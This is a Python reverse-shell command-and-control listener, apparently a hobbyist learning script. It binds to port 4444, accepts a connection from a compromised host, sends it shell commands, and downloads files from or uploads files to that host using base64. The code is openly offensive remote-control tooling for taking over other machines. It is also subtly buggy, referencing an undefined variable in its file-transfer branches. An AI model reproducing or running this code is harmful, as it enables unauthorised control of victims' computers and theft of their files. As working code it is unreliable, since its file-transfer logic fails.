import socket
import json
import base64


def server(ip,port):
	global target 
	#Target is internal socket created when we start .accept() Now to use same target in other functions make global
	listener=socket.socket(socket.AF_INET , socket.SOCK_STREAM)
	listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
	#To make sure port is reused and not busy if program crashes
	listener.bind((ip,port))
	listener.listen(0)
	 #Here our program actually starts to listen to connections and idk use of 0 
	print("Listening ----------")
	target,address =listener.accept()
	#When connection is accepted , .accept sendd target socket amd its ip so we store them
	print(f"Connected to {address}")# .accept blocks prrogram until a connection is accepted
def send(data):
	commands=json.dumps(data)
	#Simply convert data to send into json format
	target.send(commands.encode('utf-8'))
	#We send commands and encode them in utf-8 format
def recieve():
	data=' '
	while True:
		try:
			data+= target.recv(1024).decode('utf-8')
			return json.loads(data)
			# Loads converts json to python obj eg ['cmd']:['ls'] will convert to ls only
		except ValueError:
			continue
		#Loop will continue until we recieve full data
		except Exception as e:
			print(f"[ERROR] {e}")
			return ""	
def runn():
	while True:
		cmd=input('Shell accesss got yayyy $')
		send(cmd)
		if cmd == 'exit':
			break
		if not cmd.strip():
			continue
		elif cmd[:2] =='cd' and len(cmd) > 1:
			continue #cd does NOT produce output Dont wait for output just move on
		elif cmd[:8] == 'download':
			with open(command[9:], 'wb') as f:
				file_data = recieve()
				f.write(base64.b64decode(file_data))
		elif cmd[:6] == 'upload':
			with open(command[7:], 'rb') as f:	
				send(base64.b64encode(f.read().decode('utf-8')))
		try:
			result=recieve()
			print(result)
		except:
			print(f"[!] Error: {e}")
			break
server('192.168.29.142',4444)
runn()
		
